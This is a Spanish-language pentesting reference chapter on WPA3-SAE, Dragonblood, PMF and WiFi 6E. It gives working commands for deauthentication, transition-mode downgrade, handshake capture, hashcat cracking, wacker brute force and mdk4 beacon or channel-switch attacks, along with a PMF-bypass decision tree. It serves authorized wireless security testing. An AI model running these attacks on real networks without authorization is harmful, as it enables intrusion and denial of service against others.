# 13 — WPA3, MFP/PMF y WiFi 6E

## WPA3-SAE: Estado de Seguridad

WPA3-Personal usa SAE (Simultaneous Authentication of Equals) en lugar del 4-way handshake de WPA2. SAE implementa el protocolo Dragonfly, basado en criptografia de curva eliptica, lo que elimina los ataques de diccionario offline clasicos.

Sin embargo, WPA3 no es invulnerable.

---

## Dragonblood — Vulnerabilidades WPA3

Descubiertas por Mathy Vanhoef y Eyal Ronen (2019). Sitio oficial: [wpa3.mathyvanhoef.com](https://wpa3.mathyvanhoef.com/)

### CVEs Principales

| CVE | Tipo | Descripcion |
|-----|------|-------------|
| CVE-2019-9494 | Side-channel (timing/cache) | Password partitioning attack contra SAE |
| CVE-2019-9495 | Side-channel (cache) | Ataque contra EAP-pwd |
| CVE-2019-9496 | DoS | Reflection attack contra SAE |
| CVE-2019-9497 | Reflection | Reflection attack contra EAP-pwd |
| CVE-2019-9498 | Impersonation | Missing validation en EAP-pwd servidor |

### Ataque de Particion de Contraseña (CVE-2019-9494)

El ataque mas relevante para pentesting. Explota side-channels en el calculo del PWE (Password Element):

1. SAE usa "hunting and pecking" para derivar el PWE del password
2. Cada iteracion tiene ~50% probabilidad de encontrar un punto valido en la curva eliptica
3. Un atacante que mide tiempos de CPU puede determinar si la primera iteracion fue exitosa
4. Con esa informacion, particiona el diccionario a la mitad por cada medicion
5. Para un diccionario de P passwords: solo necesita log2(P) mediciones
6. Rockyou (~30M passwords): ~25 mediciones para encontrar la contraseña

**Requisitos:**
- Acceso local al dispositivo cliente (para medir timing/cache)
- O un AP falso que registre tiempos de respuesta SAE
- El AP legitimo debe usar implementacion no parcheada

**Costo practico:** Segun los investigadores, ~$1 USD en instancias Amazon EC2.

**Estado actual (2026):** La Wi-Fi Alliance reemplazo "hunting and pecking" por **Hash-to-Element (H2E)**:
- **6 GHz:** H2E es **obligatorio** para APs y clientes WPA3-SAE
- **WiFi 7 (cualquier banda):** H2E **obligatorio** para clientes
- **2.4/5 GHz legacy:** Mayoria de vendors permiten HNP o H2E
- En redes modernas con H2E, los ataques side-channel de Dragonblood estan mitigados
- Dispositivos legacy en 2.4/5 GHz con firmware viejo pueden seguir usando HNP (vulnerable)

### Ataque de Downgrade (Transition Mode)

El vector mas practico en 2025-2026. Muchas redes usan WPA2/WPA3 Transition Mode para compatibilidad:

```
AP anuncia: WPA2-PSK + WPA3-SAE (transition)
  → Cliente WPA3 puede ser forzado a conectar via WPA2
  → Capturar handshake WPA2 normal → crackeo offline clasico
```

**Tecnica:**

```bash
# 1. Identificar redes en Transition Mode
# En airodump-ng: ENC muestra "WPA2 WPA3" o "CCMP SAE"
airodump-ng --band abg wlan0mon

# 2. Montar AP falso que solo anuncia WPA2
# El cliente WPA3 en transition mode acepta WPA2
# y hace 4-way handshake clasico capturando el handshake

# 3. Alternativa: deauth selectivo
# Forzar reconexion, cliente puede caer a WPA2
aireplay-ng -0 5 -a [BSSID] -c [MAC_CLIENTE] wlan0mon

# 4. Capturar y crackear como WPA2 normal
airodump-ng -c [CH] --bssid [BSSID] -w /tmp/wpa3_downgrade wlan0mon
hashcat -m 22000 hash.hc22000 rockyou.txt -r best64.rule
```

### Herramientas Dragonblood

| Herramienta | Uso | Repo |
|-------------|-----|------|
| dragondrain | DoS contra SAE (CVE-2019-9496) | [github](https://github.com/vanhoefm/dragondrain-and-time) |
| dragonforce | Password recovery post side-channel | Parte del paper original |
| dragontime | Timing attack para particion | [github](https://github.com/vanhoefm/dragondrain-and-time) |
| wacker | Brute force online contra WPA3-SAE | [github](https://github.com/blunderbuss-wctf/wacker) |
| DragonShift | Automatiza downgrade Transition Mode | [github](https://github.com/jabbaw0nky/DragonShift) |

```bash
# wacker — brute force online WPA3-SAE
# Requiere wpa_supplicant compilado con SAE
git clone https://github.com/blunderbuss-wctf/wacker
cd wacker
# Uso basico:
python3 wacker.py --wordlist rockyou.txt --ssid "TARGET_SSID" --bssid AA:BB:CC:DD:EE:FF --interface wlan0
# NOTA: ataque ONLINE (lento, ~1 intento por segundo)
# Solo viable con passwords muy comunes o cortos
```

---

## 802.11w — Management Frame Protection (MFP/PMF)

### Que es

802.11w (tambien llamado PMF o MFP) protege los management frames (deauth, disassociation, action) con cifrado AES-CMAC. Esto hace que los ataques clasicos de deauth sean inefectivos contra clientes que usan PMF.

### Niveles de PMF

| Modo | Descripcion | Impacto en pentesting |
|------|-------------|----------------------|
| Disabled | Sin proteccion | Deauth funciona normalmente |
| Optional (Capable) | AP acepta clientes con y sin PMF | Deauth funciona contra clientes sin PMF |
| Required | Todos los clientes deben usar PMF | Deauth clasico NO funciona |

**WPA3 requiere PMF=Required.** WPA2 puede usar cualquier modo.

### Detectar PMF

```bash
# Metodo 1: iw (requiere estar conectado o en rango)
iw dev wlan0 scan dump | grep -A 20 "[SSID_OBJETIVO]"
# Buscar "RSN:" → "Capabilities:"
# MFP-required = PMF obligatorio
# MFP-capable = PMF opcional

# Metodo 2: tshark (analizar beacons capturados)
tshark -r captura.pcapng \
  -Y "wlan.fc.type_subtype == 0x08 && wlan.ssid == \"TARGET_SSID\"" \
  -T fields -e wlan.bssid -e wlan.rsn.capabilities
# Bit 6 = MFP Capable, Bit 7 = MFP Required

# Metodo 3: airodump-ng (versiones recientes)
# La columna AUTH puede mostrar "SAE" (implica PMF required)
```

### Bypass y Alternativas cuando PMF esta Activo

PMF protege los management frames, pero no es invencible.

**Investigacion clave:** Schepers & Vanhoef (WiSec 2022) demostraron que MFP no es suficiente para prevenir deauthentication. Paper: [On the Robustness of Wi-Fi Deauthentication Countermeasures](https://papers.mathyvanhoef.com/wisec2022.pdf). PoC: [github.com/domienschepers/wifi-deauthentication](https://github.com/domienschepers/wifi-deauthentication)

```
¿Deauth bloqueado por PMF?
├── Opcion 1: PMKID clientless (NO necesita deauth)
│   → hcxdumptool captura PMKID sin enviar deauths
│   → El ataque mas silencioso disponible
│
├── Opcion 2: EAPoL Logoff Injection (bypass MFP demostrado)
│   → Inyectar frame EAPoL Logoff (es DATA frame, no management)
│   → El AP hace timeout y envia deauth protegido al cliente
│   → El atacante no forja el management frame — hace que el AP lo envie
│   → PoC: github.com/domienschepers/wifi-deauthentication
│
├── Opcion 3: Channel Switch Announcement (CSA)
│   → Inyectar beacon con CSA forzando al cliente a cambiar de canal
│   → mdk4 wlan0mon d -c [CH_FALSO] -B [BSSID]
│   → NO todos los clientes lo respetan
│
├── Opcion 4: Beacon frame forgery
│   → Beacons NO estan protegidos por MFP (solo unicast management robustos)
│   → Forjar beacons con parametros diferentes causa desconexion
│   → mdk4 wlan0mon b -f ssid_list.txt -c [CANAL]
│
├── Opcion 5: Esperar desconexion natural
│   → Monitorear con airodump-ng hasta que cliente se reconecte
│   → Capturar handshake durante reconexion organica
│
└── Opcion 6: Transition Mode downgrade
    → Si el AP usa WPA2/WPA3 transition, forzar WPA2
    → Clientes WPA2 NO tienen PMF = deauth funciona
```

---

## WiFi 6 / 6E (802.11ax) — Implicaciones para Pentesting

### Que cambia

| Caracteristica | Impacto |
|----------------|---------|
| Banda 6 GHz (WiFi 6E) | Nueva superficie de ataque, herramientas aun limitadas |
| OFDMA | Multiples clientes simultaneos, mas trafico para capturar |
| Target Wake Time (TWT) | Clientes IoT mas dificiles de deautenticar |
| BSS Coloring | Distingue redes co-canal, afecta escaneo |
| SAE obligatorio en 6 GHz | No hay WPA2 en 6 GHz, solo WPA3 |

### Estado del Soporte de Herramientas (2026)

| Herramienta | 2.4/5 GHz | 6 GHz | Notas |
|-------------|-----------|-------|-------|
| aircrack-ng suite | Completo | Parcial | Soporte de canales 6 GHz en desarrollo |
| hcxdumptool | Completo | Parcial | Puede capturar desde clientes 6 GHz en 2.4 GHz |
| kismet | Completo | Si | Mejor soporte 6 GHz de las herramientas actuales |
| wifite2 | Completo | No | Sin soporte 6 GHz |
| airgeddon | Completo | Experimental | Depende del driver |
| bettercap | Completo | No | Sin soporte 6 GHz |

### Adaptador para 6 GHz

El unico chipset USB con soporte real de 6 GHz en Linux es el **MediaTek MT7921AU** (Alfa AWUS036AXML / AWUS036AXM). Ver `references/12-adaptadores.md`.

### Truco: Capturar 6 GHz desde 2.4 GHz

hcxdumptool puede capturar handshakes de clientes 6 GHz cuando estos hacen roaming o probe en bandas inferiores:

```bash
# Captura en 2.4 GHz — puede atrapar M2 de clientes 6 GHz
hcxdumptool -i wlan0mon -w /tmp/6ghz_capture.pcapng --enable_status=1
# Solo necesita un M2 del cliente
```

---

## SAE-PK (SAE Public Key)

Extension de WPA3-SAE que vincula la contraseña a una clave publica del AP. Previene Evil Twin porque un AP falso no puede reproducir la clave publica correcta.

**Estado:** Adoption muy baja en 2026. La mayoria de APs consumer no lo soportan. Cuando se encuentre, documentar como hallazgo positivo en el informe.

---

## Resumen Practico: Flujo de Ataque WPA3

```
1. ¿Es WPA3-only o Transition Mode?
   ├── Transition Mode → downgrade a WPA2 → ataque clasico
   └── WPA3-only → continuar
2. Intentar PMKID clientless (no necesita deauth, ignora PMF)
3. Si falla: verificar firmware del AP
   ├── Firmware viejo → posible Dragonblood side-channel
   └── Firmware actual → parcheado
4. wacker para brute force online (muy lento, solo passwords triviales)
5. Documentar: "WPA3-SAE correctamente implementado, sin Transition Mode"
   → Hallazgo positivo. Recomendar deshabilitar Transition Mode si existe.
```
